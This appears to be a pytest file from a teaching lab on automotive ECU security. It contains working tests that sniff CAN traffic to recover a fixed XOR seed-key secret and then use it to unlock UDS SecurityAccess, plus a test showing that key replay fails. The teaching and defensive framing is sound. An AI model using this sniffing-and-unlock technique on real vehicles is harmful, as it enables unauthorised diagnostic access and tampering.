"""Attacks against the ECU. Each attack is proven as a test: if a future
defence breaks the attack, the test goes red and we SEE it.

These are offensive tests: they show the ECU is currently vulnerable.
Week 3 adds the defences that will (intentionally) turn some of these red.
"""

import socket
import struct

import pytest

from conftest import Diag, IFACE, SECURITY_SECRET

CAN_FMT = "=IB3x8s"
CAN_SIZE = struct.calcsize(CAN_FMT)
RESP_ID = 0x7E8
REQ_ID = 0x7E0


def _raw_sniffer():
    s = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    s.bind((IFACE,))
    s.settimeout(1.0)
    return s


def _recover_secret(sniffer):
    """Drain buffered frames; return the secret once seed and key are seen."""
    seed = key = None
    while seed is None or key is None:
        try:
            raw = sniffer.recv(CAN_SIZE)
        except socket.timeout:
            return None
        can_id, length, data = struct.unpack(CAN_FMT, raw)
        can_id &= socket.CAN_SFF_MASK
        data = data[:length]
        if can_id == RESP_ID and len(data) >= 5 and data[1:3] == bytes([0x67, 0x01]):
            seed = (data[3] << 8) | data[4]
        elif can_id == REQ_ID and len(data) >= 5 and data[1:3] == bytes([0x27, 0x02]):
            key = (data[3] << 8) | data[4]
    return seed ^ key


def test_sniffing_recovers_the_secret(diag):
    """Eavesdropping ONE unlock reveals the fixed secret (0x1234)."""
    sniffer = _raw_sniffer()
    try:
        assert diag.unlock() is True          # a legitimate unlock happens
        secret = _recover_secret(sniffer)     # the attacker watched it
    finally:
        sniffer.close()
    assert secret == SECURITY_SECRET


def test_attacker_unlocks_with_recovered_secret(ecu):
    """With the secret, an attacker unlocks using any fresh seed."""
    attacker = Diag()
    try:
        attacker.request([0x10, 0x03])
        seed_resp = attacker.request([0x27, 0x01])
        seed = (seed_resp[2] << 8) | seed_resp[3]
        key = seed ^ SECURITY_SECRET          # no brute force: computed once
        resp = attacker.request([0x27, 0x02, key >> 8, key & 0xFF])
        assert resp == bytes([0x67, 0x02])    # unlocked on the FIRST try
    finally:
        attacker.close()


def test_naive_key_replay_fails(diag):
    """Replaying a captured key against a NEW seed fails: the seed changed.

    This is why challenge-response beats a dumb replay, and why the real
    weakness is the guessable algorithm, not a replayable key.
    """
    diag.request([0x10, 0x03])
    seed1 = diag.request([0x27, 0x01])
    key1 = ((seed1[2] << 8) | seed1[3]) ^ SECURITY_SECRET  # valid for seed1
    # A new seed is issued; the old key no longer matches.
    diag.request([0x27, 0x01])
    resp = diag.request([0x27, 0x02, key1 >> 8, key1 & 0xFF])
    assert resp == bytes([0x7F, 0x27, 0x35])  # invalidKey
